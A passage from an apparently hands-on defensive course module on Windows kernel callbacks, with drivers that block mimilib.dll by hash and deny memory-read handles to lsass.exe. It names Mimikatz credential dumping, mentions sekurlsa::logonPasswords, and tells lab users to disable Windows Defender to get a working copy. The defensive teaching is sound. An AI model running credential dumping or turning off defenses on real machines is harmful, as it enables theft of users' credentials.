Of course, this method is no safeguard against false positives; but it greatly helps to cast doubt on the possible integrity of the process's call stack. A mismatch between the two stacks may suggest that the process is masking its call stack in order to bypass defenses that rely on stack analysis. More detailed analyses of the process and its call stack can then be carried out, in particular by checking that the call stack complies with the [`Windows x64 calling convention`](https://learn.microsoft.com/en-us/cpp/build/x64-calling-convention?view=msvc-170) and that the space reserved for local variables and parameters is correct.

Malware compiled by an attacker `will not come with CET compatibility`.  This method can be used to identify possible stack inconsistencies when stack injection or manipulation has taken place in a CET-compatible process, which is the case with `many web browsers and system processes`. 

CET and Shadow Stacks are wonderful technologies that are `gradually being integrated into Windows NT environments` and `will become widespread in the future`, in a world where call stack corruptions are a major problem in many offensive scenarios, from binary exploitation to bypassing defences. Thus, it's well worth knowing how it can be used to mitigate threats.


# In-Memory Image Load Callback

The process creation callback only notifies us when a process (`.exe`) is launched, which is adequate if that’s the only event we want to track. However, there is a more versatile callback that offers broader coverage by triggering whenever a PE image is loaded into memory. This enables us to monitor not just the loading of executable files (`.exe`), but also DLLs (`.dll`) and drivers (`.sys`), significantly broadening our detection capabilities.

To achieve this, we can use the [PsSetLoadImageNotifyRoutine](https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/ntddk/nf-ntddk-pssetloadimagenotifyroutine) function to register a callback of type [PLOAD_IMAGE_NOTIFY_ROUTINE](https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/ntddk/nc-ntddk-pload_image_notify_routine), which will notify us each time a new image is loaded into memory.

```c
NTSTATUS PsSetLoadImageNotifyRoutine(
  [in] PLOAD_IMAGE_NOTIFY_ROUTINE NotifyRoutine
);
```

According to the documentation, the prototype of a callback function of type `PLOAD_IMAGE_NOTIFY_ROUTINE` is as follows:

```c
void PloadImageNotifyRoutine(
  [in, optional] PUNICODE_STRING FullImageName,
  [in]           HANDLE ProcessId,
  [in]           PIMAGE_INFO ImageInfo
);
```

The callback function provides us with the name of the loaded image, the `ProcessId` of the process that loaded it, and additional details about the module through the `ImageInfo` parameter, which is of type <a href="https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/ntddk/ns-ntddk-_image_info">IMAGE_INFO</a>.

This last parameter includes information such as the addressing mode of the image (x64 or x86), `ImageMappedToAllPids`, which specifies if the image is mapped to be shared across all processes (as with native DLLs, for instance), and `ImageSignatureLevel`, which indicates the signing level of the image, providing clues about its integrity. It also contains more basic information, such as `ImageBase`, which holds the base address of the image in memory, and `ImageSize`, which gives the size of the image.

```c
typedef struct _IMAGE_INFO {
  union {
    ULONG Properties;
    struct {
      ULONG ImageAddressingMode : 8;
      ULONG SystemModeImage : 1;
      ULONG ImageMappedToAllPids : 1;
      ULONG ExtendedInfoPresent : 1;
      ULONG MachineTypeMismatch : 1;
      ULONG ImageSignatureLevel : 4;
      ULONG ImageSignatureType : 3;
      ULONG ImagePartialMap : 1;
      ULONG Reserved : 12;
    };
  };
  PVOID  ImageBase;
  ULONG  ImageSelector;
  SIZE_T ImageSize;
  ULONG  ImageSectionNumber;
} IMAGE_INFO, *PIMAGE_INFO;
```

This is also a purely informational callback, meaning we cannot control whether or not an image is allowed to be loaded into memory. The callback informs us when an image is loaded, and the only way to prevent it indirectly is by terminating the process responsible for the load.

---

## Prevent DLL Loading

<div class="card bg-light">
    <div class="card-body">
				 <p class="mb-0">Let's navigate to the bottom of this section and click on "<code>Click here to spawn the target system!</code>". 
				   Then, let's RDP into the Target IP using the provided credentials. 
				   The vast majority of the actions/commands covered from this point up to end of this section can be replicated inside the target, offering a more comprehensive grasp of the topics presented. </p>
    </div>
</div>

<u>Within the test VM, we can locate the compiled sample program, and tools at the following paths:</u>

- **LoadLibrary.exe**: `C:\Kernel-Telemetry-Test\Artifacts\LoadLibrary.exe`
- **mimilib.dll**: `C:\Kernel-Telemetry-Test\Artifacts\mimilib.dll`

---

<div class="card bg-light">
    <div class="card-body">
	  <p class="mb-0">The <code>ImageMonitor</code> Visual Studio project (<code>C:\Kernel-Telemetry-Dev\Kernel-Telemetry-Drivers\ImageMonitor.sln</code>) contains all the code demonstrated here.</p>
    </div>
</div>

In the following proof of concept, we will create a defensive driver aimed at identifying a DLL's signature by hashing it and preventing the loading of malicious DLLs, like `mimilib.dll`.

First, we calculate the SHA-256 hash of `mimilib.dll`:

```powershell
PS C:\Kernel-Telemetry-Test\Artifacts\> Get-FileHash -Algorithm SHA256 -Path ".\mimilib.dll"         

Algorithm       Hash
---------       ----
SHA256          7FFCE7F6D7262F214D78E6B7FD8D07119835CBA4B04CE334260665D7C8FB369A
```

On the driver's side, we will also need to import the header file `sha256utils.h`, which provides utility functions for calculating the SHA-256 hash. This header is provided with the module's resources.

<div class="card bg-light">
    <div class="card-body">
	  <p class="mb-0"><code>sha256utils.h</code> is included within the modules resources under <code>C:\Kernel-Telemetry-Dev\utility\kernel-mode\sha256utils.h</code></p></div>
</div>

```cpp
#include "utils.h"
#include "sha256utils.h"
```

Next, we define the `checkForMimilibHash` function, which takes a SHA-256 hash as input and verifies whether it matches the known hash of `mimilib.dll`:

```cpp
BOOLEAN checkForMimilibHash(BYTE hash[SHA256_BLOCK_SIZE]) {

    // mimilib.dll SHA256 hash
	// 7ffce7f6d7262f214d78e6b7fd8d07119835cba4b04ce334260665d7c8fb369a

    BYTE specificHash[SHA256_BLOCK_SIZE] = {
        0x7f, 0xfc, 0xe7, 0xf6, 0xd7, 0x26, 0x2f, 0x21,
        0x4d, 0x78, 0xe6, 0xb7, 0xfd, 0x8d, 0x07, 0x11,
        0x98, 0x35, 0xcb, 0xa4, 0xb0, 0x4c, 0xe3, 0x34,
        0x26, 0x06, 0x65, 0xd7, 0xc8, 0xfb, 0x36, 0x9a
    };

    if (memcmp(hash, specificHash, SHA256_BLOCK_SIZE) == 0) {
        return TRUE;
    }

	return FALSE;
}
```

The callback function `LoadImageNotifyRoutine` will monitor the loading of images. When an image is loaded, it opens the file, reads its contents, and computes its SHA-256 hash. If the hash matches a known malicious hash (here, `mimilib`'s), it logs an alert and terminates the associated process to prevent potential malicious activity:

```cpp
void LoadImageNotifyRoutine(PUNICODE_STRING FullImageName, HANDLE ProcessId, PIMAGE_INFO ImageInfo) {
    UNREFERENCED_PARAMETER(ProcessId);

    if (FullImageName == NULL || ImageInfo == NULL) {
        return;
    }

    HANDLE hFile;
    OBJECT_ATTRIBUTES objAttr;
    IO_STATUS_BLOCK ioStatusBlock;
    UNICODE_STRING fileName = *FullImageName;

    InitializeObjectAttributes(&objAttr, &fileName, OBJ_CASE_INSENSITIVE | OBJ_KERNEL_HANDLE, NULL, NULL);
    NTSTATUS status = ZwCreateFile(&hFile, GENERIC_READ, &objAttr, &ioStatusBlock, NULL, FILE_ATTRIBUTE_NORMAL, FILE_SHARE_READ, FILE_OPEN, FILE_SYNCHRONOUS_IO_NONALERT, NULL, 0);

    if (!NT_SUCCESS(status)) {
        return;
    }

    BYTE buffer[4096];
    ULONG bytesRead;
    SHA256_CTX sha256;
    SHA256Init(&sha256);

    while (NT_SUCCESS(ZwReadFile(hFile, NULL, NULL, NULL, &ioStatusBlock, buffer, sizeof(buffer), NULL, NULL)) && ioStatusBlock.Information > 0) {
        bytesRead = (ULONG)ioStatusBlock.Information;
        SHA256Update(&sha256, buffer, bytesRead);
    }

    ZwClose(hFile);

    BYTE hash[SHA256_BLOCK_SIZE];
    SHA256Final(hash, &sha256);

    if (checkForMimilibHash(hash)) {
        DbgPrint("[X] Mimilib.dll hash detected !\n");
        TerminateProcess(ProcessId);
    }
}
```

The `DriverEntry` and `DriverUnload` routines register and unregister the callback as follows, using <a href="https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/ntddk/nf-ntddk-pssetloadimagenotifyroutine">PsSetLoadImageNotifyRoutine</a> and <a href="https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/ntddk/nf-ntddk-psremoveloadimagenotifyroutine">PsRemoveLoadImageNotifyRoutine</a>:

```cpp
extern "C" VOID DriverUnload(PDRIVER_OBJECT DriverObject) {

	UNREFERENCED_PARAMETER(DriverObject);

	NTSTATUS status = PsRemoveLoadImageNotifyRoutine(LoadImageNotifyRoutine);
	if (!NT_SUCCESS(status)) {
		DbgPrint("Failed to remove load image notify routine: 0x%X\n", status);
		return;
	}

	DbgPrint("[*] Driver unloaded...\n");
}

extern "C" NTSTATUS DriverEntry(PDRIVER_OBJECT DriverObject, PUNICODE_STRING RegistryPath) {

	UNREFERENCED_PARAMETER(DriverObject);
    UNREFERENCED_PARAMETER(RegistryPath);

    NTSTATUS status = PsSetLoadImageNotifyRoutine(LoadImageNotifyRoutine);
    if (!NT_SUCCESS(status)) {
        DbgPrint("Failed to set load image notify routine: 0x%X\n", status);
        return status;
    }

	DriverObject->DriverUnload = DriverUnload;
	DbgPrint("Driver loaded...\n");

    return STATUS_SUCCESS;
}
```

Once compiled, the driver is deployed to the test machine using `deploy.ps1`.

```powershell
PS C:\Kernel-Telemetry-Dev\Kernel-Telemetry-Drivers> .\deploy.ps1 ImageMonitor
```

Once the driver has been deployed, we use the `LoadLibrary.exe` utility to simulate the loading of `mimilib.dll` onto memory:

```powershell
PS C:\Kernel-Telemetry-Test\Artifacts> .\LoadLibrary.exe .\mimilib.dll
```

Therefore, the process for which `mimilib.dll` was loaded is immediately terminated by the driver:

```shell
[X] Mimilib.dll hash detected !
[*] Terminating Process...
```

Once we are done with testing, we unload the driver using `undeploy.ps1`.

```powershell
PS C:\Kernel-Telemetry-Test> undeploy.ps1 ImageMonitor
```

![Debugger output indicates driver loaded and Mimilib.dll hash detected, followed by process termination. PowerShell window shows command to load Mimilib.dll using LoadLibrary.exe.](images/module-303-057.png)

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">
            The implemented detection method aligns with MITRE D3FEND's 
            <a href="https://d3fend.mitre.org/technique/d3f:FileHashing/">File Hashing (D3-FH)</a> technique, 
            which involves comparing file hashes against known values to detect malicious or unauthorized files. 
            Additional complementary techniques include 
            <a href="https://d3fend.mitre.org/technique/d3f:ExecutableDenylisting/">Executable Denylisting (D3-EDL)</a>, 
            <a href="https://d3fend.mitre.org/technique/d3f:FileHashReputationAnalysis/">File Hash Reputation Analysis (D3-FHRA)</a>, and 
            <a href="https://d3fend.mitre.org/technique/d3f:ExecutableAllowlisting/">Executable Allowlisting (D3-EAL)</a>, 
            which enhance the detection and prevention of unauthorized code execution.
        </p>
    </div>
</div>

It is the internal function `PsCallImageNotifyRoutines` that is responsible for invoking the notification callbacks of drivers for this type of event:

```cpp
__int64 __fastcall PsCallImageNotifyRoutines(__int128 *a1, __int64 a2, __int64 a3, __int64 a4)
{
 
  <SNIP>
  
      v12 = (char *)&PspLoadImageNotifyRoutine;
    do
    {
      v13 = ExReferenceCallBackBlock(v12);
      v14 = v13;
      if ( v13 )
      {
        v16 = *(void (__fastcall **)(__int128 *, __int64, _DWORD *))(v13 + 8);
 
  <SNIP>		
}
```

The `MiMapViewOfImageSection` function in the Windows kernel handles mapping a memory section as an executable image into user space. It is commonly invoked when a module is loaded into a process. Afterward, it calls the `PsCallImageNotifyRoutines` function to notify the concerned drivers:

```cpp
__int64 __fastcall MiMapViewOfImageSection(__int64 *a1, __int64 a2, unsigned __int64 *a3, _QWORD *a4, __int64 a5, int a6, int a7, char a8)
{
    <SNIP>

	PsCallImageNotifyRoutines((__int128 *)(v51 + 88), v11, (__int64)&v105, v51);
	
    <SNIP>
}
```

This type of callback is also triggered when a driver is loaded into memory within the kernel, allowing us to capture events related to the loading of kernel modules. For driver loading, the callbacks are dispatched through the `MiDriverLoadSucceeded` function:

```cpp
_int64 __fastcall MiDriverLoadSucceeded(__int64 a1, __int64 a2, __int128 *a3, __m128i *a4, __int64 a5, char a6)
{
    <SNIP>
   
    PsCallImageNotifyRoutines(a3, 0LL, (__int64)&v19, v12);

    <SNIP>
}
```


# Object Handles Notification Callback

The final type of callback notification we will cover allows us to receive alerts during handle operations involving different types of objects. The <a href="https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/wdm/nf-wdm-obregistercallbacks">ObRegisterCallbacks</a> function is used to register the callback routines. The `RegistrationHandle` parameter plays a key role here. It is an output value that uniquely `identifies the registered set of callbacks`. This handle must be retained, as it will be required later to unregister those same callbacks using <a href="https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/wdm/nf-wdm-obunregistercallbacks">ObUnRegisterCallbacks</a>.

```cpp
NTSTATUS ObRegisterCallbacks(
  [in]  POB_CALLBACK_REGISTRATION CallbackRegistration,
  [out] PVOID                     *RegistrationHandle
);
```

<div class="card bg-light">
    <div class="card-body">
	  <p class="mb-0">We must include the <code>/INTEGRITYCHECK</code> parameter in the solution's compilation settings to gain access to this type of callback. (Right Click on the Project -> Linker -> Command Line -> add <code>/INTEGRITYCHECK</code>).
</p></div>
</div>

We can also specify the driver's altitude, which `determines the driver's priority order`, the callback registration version where we must specify <a href="https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/wdm/ns-wdm-_ob_callback_registration">`OB_FLT_REGISTRATION_VERSION`</a> according to the documentation, `OperationRegistrationCount` indicating the number of entries in `OperationRegistration`, and `RegistrationContext`, which specifies a stack-defined context that is passed to the callback functions when they are executed. Most importantly, we have `OperationRegistration`, which allows us to specify the pre-operation and post-operation callback functions.

```cpp
typedef struct _OB_CALLBACK_REGISTRATION {
  USHORT                    Version;
  USHORT                    OperationRegistrationCount;
  UNICODE_STRING            Altitude;
  PVOID                     RegistrationContext;
  OB_OPERATION_REGISTRATION *OperationRegistration;
} OB_CALLBACK_REGISTRATION, *POB_CALLBACK_REGISTRATION;
```

We can set these values as follows to register for handle operation notifications with only a single pair of callback functions (pre-op and post-op) and without assigning any specific context to these functions. 

```cpp
OB_CALLBACK_REGISTRATION callbackRegistration;
OB_OPERATION_REGISTRATION operationRegistration;
UNICODE_STRING altitude;

RtlInitUnicodeString(&altitude, L"320000");

callbackRegistration.Version = OB_FLT_REGISTRATION_VERSION;
callbackRegistration.OperationRegistrationCount = 1;
callbackRegistration.Altitude = altitude;
callbackRegistration.RegistrationContext = NULL;
callbackRegistration.OperationRegistration = &operationRegistration;
```

Let's now take a closer look at the `OperationRegistration` member, which is of type `OB_OPERATION_REGISTRATION`. In this structure, we specify the type of object we're interested in under `ObjectType` and the type of operation we want to monitor, which we define in `Operations`.

We then specify the `PreOperation` and `PostOperation` callback functions that will be triggered, respectively, before and after the specified operation is performed on an object of the designated type.

```cpp
typedef struct _OB_OPERATION_REGISTRATION {
  POBJECT_TYPE                *ObjectType;
  OB_OPERATION                Operations;
  POB_PRE_OPERATION_CALLBACK  PreOperation;
  POB_POST_OPERATION_CALLBACK PostOperation;
} OB_OPERATION_REGISTRATION, *POB_OPERATION_REGISTRATION;
```

Here is a list of object types that can be specified in the `ObjectType` field for monitoring during handle operations:

| Handle Type                     | Description                                                                                                 |
|---------------------------------|-------------------------------------------------------------------------------------------------------------|
| **``ExEventObjectType``**           | Represents an event object, used for synchronization between threads and processes within the kernel.       |
| **``ExSemaphoreObjectType``**       | Represents a semaphore, used for controlling access to shared resources in concurrent processing.           |
| **``IoFileObjectType``**            | Represents a file or I/O device object, used to interact with files or devices at the kernel level.         |
| **``PsProcessType``**               | Represents a process object, providing access to information and control over a process in the system.      |
| **``PsThreadType``**                | Represents a thread object, used for managing and controlling threads within processes.                     |
| **``SeTokenObjectType``**           | Represents a security token object, containing authentication and access control information.               |
| **``TmEnlistmentObjectType``**      | Represents an enlistment in a transaction, used in the kernel’s Transaction Manager for resource management.|
| **``TmResourceManagerObjectType``** | Represents a resource manager, which coordinates resource handling in transactional operations.             |
| **``TmTransactionManagerObjectType``** | Represents a transaction manager, responsible for managing transactions at the kernel level.           |
| **``TmTransactionObjectType``**     | Represents a transaction object, used in transactional operations to ensure consistency across resources.   |

Only two documented types of handle operations can be intercepted: handle creation and handle duplication. These are the constants that must be specified in the `Operation` member of the `OB_OPERATION_REGISTRATION` structure. Below is a table showing the two [documented](https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/wdm/ns-wdm-_ob_operation_registration#members) constants that represent these operations:


| Operation                  | Description                                                                                                                       |
|----------------------------|-----------------------------------------------------------------------------------------------------------------------------------|
| `OB_OPERATION_HANDLE_CREATE`  | A handle to a process or thread is about to be created. Intercepts native calls like `NtCreateProcess`, `NtCreateThread`, and Win32 APIs such as [`CreateProcessA`](https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-createprocessa) and [`CreateThread`](https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-createthread). |
| `OB_OPERATION_HANDLE_DUPLICATE` | A handle to a process or thread is about to be duplicated. Intercepts native calls like `NtDuplicateObject` and Win32 functions such as [`DuplicateHandle`](https://learn.microsoft.com/en-us/windows/win32/api/handleapi/nf-handleapi-duplicatehandle).                       |


The types of events that can be monitored for each object type are <a href="https://learn.microsoft.com/en-us/windows/win32/procthread/process-security-and-access-rights">documented</a> by Microsoft. For instance, the table below outlines the operation types that can be intercepted for handles on objects of type `Process` (`PsProcessType`):

| Flag                       | Allowed Operations                                                                                             |
|----------------------------|----------------------------------------------------------------------------------------------------------------|
| ``PROCESS_CREATE_PROCESS``     | Create a new child process of the process.                                                                    |
| ``PROCESS_CREATE_THREAD``      | Create a new thread in the context of the process.                                                            |
| ``PROCESS_DUP_HANDLE``         | Duplicate handles to or from the context of the process, such as by calling the user-mode `DuplicateHandle` routine. |
| ``PROCESS_SET_QUOTA``          | Set the working set size for the process, such as by calling the user-mode SetProcessWorkingSetSize` routine.    |
| ``PROCESS_SET_INFORMATION``    | Modify process settings, such as by calling the user-mode `SetPriorityClass` routine.                            |
| ``PROCESS_SUSPEND_RESUME``     | Suspend or resume the process.                                                                                |
| ``PROCESS_TERMINATE``          | Terminate the process, such as by calling the user-mode `TerminateProcess` routine.                             |
| ``PROCESS_VM_OPERATION``       | Modify the address space of the process, such as by calling the user-mode `WriteProcessMemory` and `VirtualProtectEx` routines. |
| ``PROCESS_VM_WRITE``           | Write to the address space of the process, such as by calling the user-mode `WriteProcessMemory` routine.        |


The table below shows the types of <a href="https://learn.microsoft.com/en-us/windows/win32/procthread/thread-security-and-access-rights">operations that can be monitored</a> when a handle is opened on an object of type `Thread` (`PsThreadType`).

| Flag                          | Allowed Operations                                                                                                      |
|-------------------------------|-------------------------------------------------------------------------------------------------------------------------|
| ``THREAD_DIRECT_IMPERSONATION``    | Enable a server thread to impersonate one of its clients.                                                             |
| ``THREAD_IMPERSONATE``             | Impersonate the operating system's anonymous logon token, such as by calling the user-mode `ImpersonateAnonymousToken` routine. |
| `THREAD_SET_CONTEXT`             | Modify the thread's execution context, such as by calling the user-mode `SetThreadContext` routine.                      |
| ``THREAD_SET_INFORMATION``         | Modify thread settings, such as by calling the user-mode *`etThreadIdealProcessor` routine. The operations that are permitted by this access right are a superset of those that are permitted by the ``THREAD_SET_LIMITED_INFORMATION`` access right. |
| ``THREAD_SET_LIMITED_INFORMATION`` | Modify a limited set of thread settings, such as by calling the user-mode `SetThreadAffinityMask` and `SetThreadPriorityBoost` routines. |
| ``THREAD_SET_THREAD_TOKEN``        | Modify properties of the thread's impersonation token, such as by calling the user-mode `SetTokenInformation` routine.    |
| ``THREAD_SUSPEND_RESUME``          | Suspend or resume the thread, such as by calling the user-mode SuspendThread and `ResumeThread` routines.                |
| ``THREAD_TERMINATE``               | Terminate the thread, such as by calling the user-mode `TerminateThread` routine.        

A pre-operation callback function can be defined as follows. It takes as its second parameter a pointer to the pre-operation information.

```cpp
OB_PREOP_CALLBACK_STATUS PreOperationCallback(
    PVOID RegistrationContext,
    POB_PRE_OPERATION_INFORMATION OperationInformation
)
```

The <a href="https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/wdm/ns-wdm-_ob_pre_operation_information">OB_PRE_OPERATION_INFORMATION</a> structure provides details about a handle operation in its pre-phase. The `Operation` member specifies the type of operation, such as creating or duplicating a handle. The `KernelHandle` flag indicates if the handle is a kernel handle. `Object` points to the target object that is involved in the operation, while `ObjectType` identifies the object type, such as a process or thread. `CallContext` holds driver-specific information for the operation, and `Parameters` contains additional details specific to the operation type:

```cpp
typedef struct _OB_PRE_OPERATION_INFORMATION {
  OB_OPERATION                 Operation;
  union {
    ULONG Flags;
    struct {
      ULONG KernelHandle : 1;
      ULONG Reserved : 31;
    };
  };
  PVOID                        Object;
  POBJECT_TYPE                 ObjectType;
  PVOID                        CallContext;
  POB_PRE_OPERATION_PARAMETERS Parameters;
} OB_PRE_OPERATION_INFORMATION, *POB_PRE_OPERATION_INFORMATION;
```

The `OB_PRE_OPERATION_PARAMETERS` union is used within an `ObjectPreCallback` routine to represent parameters related to handle operations. It includes two members: `CreateHandleInformation`, which provides details when a new handle is being created, and `DuplicateHandleInformation`, which holds information when an existing handle is being duplicated.
  
```cpp
typedef union _OB_PRE_OPERATION_PARAMETERS {
  OB_PRE_CREATE_HANDLE_INFORMATION    CreateHandleInformation;
  OB_PRE_DUPLICATE_HANDLE_INFORMATION DuplicateHandleInformation;
} OB_PRE_OPERATION_PARAMETERS, *POB_PRE_OPERATION_PARAMETERS;
```

For instance, the ``OB_PRE_CREATE_HANDLE_INFORMATION`` structure is used to provide information to an ``ObjectPreCallback`` routine about a handle that is being opened. It contains two members: ``DesiredAccess``, which specifies the access rights that are being requested for the handle, and ``OriginalDesiredAccess``, which indicates the original access rights that were requested before any modifications by the callback routine. It is the value of ``DesiredAccess`` that we will modify, if needed, to change the access rights for the handle to the object before it is established.

```cpp
typedef struct _OB_PRE_CREATE_HANDLE_INFORMATION {
  ACCESS_MASK DesiredAccess;
  ACCESS_MASK OriginalDesiredAccess;
} OB_PRE_CREATE_HANDLE_INFORMATION, *POB_PRE_CREATE_HANDLE_INFORMATION;
```

On the other hand, the `OB_PRE_DUPLICATE_HANDLE_INFORMATION` structure provides detailed information to an `ObjectPreCallback` routine about a handle being duplicated (for example, using <a href="https://learn.microsoft.com/en-us/windows/win32/api/handleapi/nf-handleapi-duplicatehandle">DuplicateHandle()</a>). It includes four members:

- `DesiredAccess`, which specifies the access rights requested for the duplicated handle.  
- `OriginalDesiredAccess`, which indicates the original access rights before any modifications by the callback.
- `SourceProcess`, a pointer to the process object from which the handle is being duplicated.  
- `TargetProcess`, a pointer to the process object that will receive the duplicated handle.

```cpp
typedef struct _OB_PRE_DUPLICATE_HANDLE_INFORMATION {
  ACCESS_MASK DesiredAccess;
  ACCESS_MASK OriginalDesiredAccess;
  PVOID       SourceProcess;
  PVOID       TargetProcess;
} OB_PRE_DUPLICATE_HANDLE_INFORMATION, *POB_PRE_DUPLICATE_HANDLE_INFORMATION;
```

As a result, pre-operation callbacks are typically the most useful for preventing illegitimate handles. However, it is also possible to set a post-operation callback, which has the following prototype:

```cpp
VOID PostOperationCallback(
    PVOID RegistrationContext,
    POB_POST_OPERATION_INFORMATION OperationInformation
)
```

Similar to `OB_PRE_OPERATION_INFORMATION`, the `OB_POST_OPERATION_INFORMATION` structure, which holds post-operation information, contains the same members, with an additional `ReturnStatus` member of type <a href="https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-erref/596a1078-e883-4972-9bbc-49e60bebca55">NTSTATUS</a> that indicates `the status of the operation` once it has been completed.

```cpp
typedef struct _OB_POST_OPERATION_INFORMATION {
  OB_OPERATION                  Operation;
  union {
    ULONG Flags;
    struct {
      ULONG KernelHandle : 1;
      ULONG Reserved : 31;
    };
  };
  PVOID                         Object;
  POBJECT_TYPE                  ObjectType;
  PVOID                         CallContext;
  NTSTATUS                      ReturnStatus;
  POB_POST_OPERATION_PARAMETERS Parameters;
} OB_POST_OPERATION_INFORMATION, *POB_POST_OPERATION_INFORMATION;
```

---

## Detect Suspicious Handles - Credentials Dumping

<div class="card bg-light">
    <div class="card-body">
				 <p class="mb-0">Let's navigate to the bottom of this section and click on "<code>Click here to spawn the target system!</code>". 
				   Then, let's RDP into the Target IP using the provided credentials. 
				   The vast majority of the actions/commands covered from this point up to end of this section can be replicated inside the target, offering a more comprehensive grasp of the topics presented. </p>
    </div>
</div>

<u>Within the test VM, we can locate the compiled sample program, and tools at the following paths:</u>

- **mimikatz.exe**: `C:\Kernel-Telemetry-Test\Artifacts\mimikatz.exe`
- **EvilHandle.exe**: `C:\Kernel-Telemetry-Test\Artifacts\EvilHandle.exe`

---

<div class="card bg-light">
    <div class="card-body">
	  <p class="mb-0">The <code>HandleMonitor</code> Visual Studio project (<code>C:\Kernel-Telemetry-Dev\Kernel-Telemetry-Drivers\HandleMonitor.sln</code>) contains all the code demonstrated here.</p>
    </div>
</div>

In the following example, we aim to block a post-exploitation attempt that involves accessing the memory of the `lsass.exe` process. Tools such as `mimikatz.exe` typically attempt to create a handle with read access to the memory of `lsass.exe`, which includes requesting the `PROCESS_VM_READ` (`0x0010`) permission. The approach is straightforward: deny any handle creation request that includes this access right on the `lsass.exe` process.

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">
            Dumping the memory of the Local Security Authority Subsystem Service (LSASS) is categorized by the MITRE ATT&CK framework as sub-technique 
            <a href="https://attack.mitre.org/techniques/T1003/001/">T1003.001</a> under the broader technique of 
            <a href="https://attack.mitre.org/techniques/T1003/">OS Credential Dumping (T1003)</a>.
        </p>
    </div>
</div>


The following code shows the implementation of the `pre-operation callback` routine:

```cpp
#include "utils.h"

PVOID registrationHandle;

OB_PREOP_CALLBACK_STATUS PreOperationCallback(
    PVOID RegistrationContext,
    POB_PRE_OPERATION_INFORMATION OperationInformation
)
{
	UNREFERENCED_PARAMETER(RegistrationContext);

    PEPROCESS targetProcess = (PEPROCESS)OperationInformation->Object;
    PUNICODE_STRING targetImageFileName;
	SeLocateProcessImageName(targetProcess, &targetImageFileName);

    if (UnicodeStringContains(targetImageFileName, L"lsass.exe") || UnicodeStringContains(targetImageFileName, L"LSASS.exe")) {
        if (OperationInformation->Operation == OB_OPERATION_HANDLE_CREATE) {

			int accessMask = OperationInformation->Parameters->CreateHandleInformation.DesiredAccess;

            PEPROCESS callingProcess = IoGetCurrentProcess();
            PUNICODE_STRING callingProcessPath;
            SeLocateProcessImageName(callingProcess, &callingProcessPath);

            char* callingProc = PsGetProcessImageFileName(callingProcess);
            DbgPrint("[!] Process %s requests to create a handle to %wZ\n"
                "\t[+] Process path: %wZ\n",
                callingProc,
                targetImageFileName,
                callingProcessPath);

                if (accessMask & PROCESS_VM_READ) { // Check if the access mask contain PROCESS_VM_READ
					DbgPrint("\t[+] Access rights with PROCESS_VM_READ !\n");
                    OperationInformation->Parameters->CreateHandleInformation.DesiredAccess = PROCESS_TERMINATE;
                    DbgPrint("\t[+] Handle request rejected\n");
                }
            }
        }
    
    return OB_PREOP_SUCCESS;
}
```

In the `DriverEntry` function, we register our pre-operation callback and specify that we wish to apply it to callbacks related to inter-process handle creation requests:

```cpp
void DriverUnload(PDRIVER_OBJECT DriverObject)
{
	UNREFERENCED_PARAMETER(DriverObject);
    ObUnRegisterCallbacks(registrationHandle);
}

extern "C" NTSTATUS DriverEntry(PDRIVER_OBJECT DriverObject, PUNICODE_STRING RegistryPath)
{

	UNREFERENCED_PARAMETER(RegistryPath);

    OB_CALLBACK_REGISTRATION callbackRegistration;
    OB_OPERATION_REGISTRATION operationRegistration;
    UNICODE_STRING altitude;
    NTSTATUS status;

    RtlInitUnicodeString(&altitude, L"320002");

    operationRegistration.ObjectType = PsProcessType;		// Concerns only handles on processes
    operationRegistration.Operations = OB_OPERATION_HANDLE_CREATE; // Handle creation operation
    operationRegistration.PreOperation = PreOperationCallback; // Callback function 
    operationRegistration.PostOperation = NULL; // No post-operation

    callbackRegistration.Version = OB_FLT_REGISTRATION_VERSION;
    callbackRegistration.OperationRegistrationCount = 1;
    callbackRegistration.Altitude = altitude;
    callbackRegistration.RegistrationContext = NULL;
    callbackRegistration.OperationRegistration = &operationRegistration;

    status = ObRegisterCallbacks(&callbackRegistration, &registrationHandle);

    if (!NT_SUCCESS(status)) {
        return status;
    }

    DbgPrint("[*] Driver loaded...\n");

    DriverObject->DriverUnload = DriverUnload;
    return STATUS_SUCCESS;
}
```

Once compiled, the driver is deployed to the test machine using `deploy.ps1`.

```powershell
PS C:\Kernel-Telemetry-Dev\Kernel-Telemetry-Drivers> .\deploy.ps1 HandleMonitor
```

Thus, once `mimikatz.exe` has been launched from an elevated prompt, access to the memory of `lsass.exe` becomes impossible because the handle creation request is immediately rejected as soon as it is made.

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">
            Note: The initial version of Mimikatz located in <code>C:\Kernel-Telemetry-Test\Artifacts</code> does not allow dumping memory content of <code>LSASS.exe</code>. To achieve this, disable Windows Defender and obtain a fresh copy of Mimikatz from the <a href="https://github.com/gentilkiwi/mimikatz/releases/tag/2.2.0-20220919" target="_blank" rel="noopener noreferrer">official Mimikatz repository</a> or from the <a href="https://github.com/ParrotSec/mimikatz/tree/master/x64" target="_blank" rel="noopener noreferrer">ParrotSec repository</a>. A fresh copy enables dumping <code>LSASS.exe</code>.
        </p>
    </div>
</div>

![Debugger output shows mimikatz.exe requesting a handle to lsass.exe with PROCESS_VM_READ access, both requests rejected. PowerShell window runs mimikatz.exe, showing version info and errors for sekurlsa::logonPasswords. Debugger status indicates "BUSY Debuggee is running...".](images/module-303-058.png)

Once we are done with testing, we unload the driver using `undeploy.ps1`.

```powershell
PS C:\Kernel-Telemetry-Test> undeploy.ps1 HandleMonitor
```

<div class="card bg-light">
    <div class="card-body">
        <p class="mb-0">
            Monitoring handle operations through <code>ObRegisterCallbacks</code> aligns with MITRE D3FEND techniques such as 
            <a href="https://d3fend.mitre.org/technique/d3f:SystemCallAnalysis/">System Call Analysis (D3-SCA)</a>, 
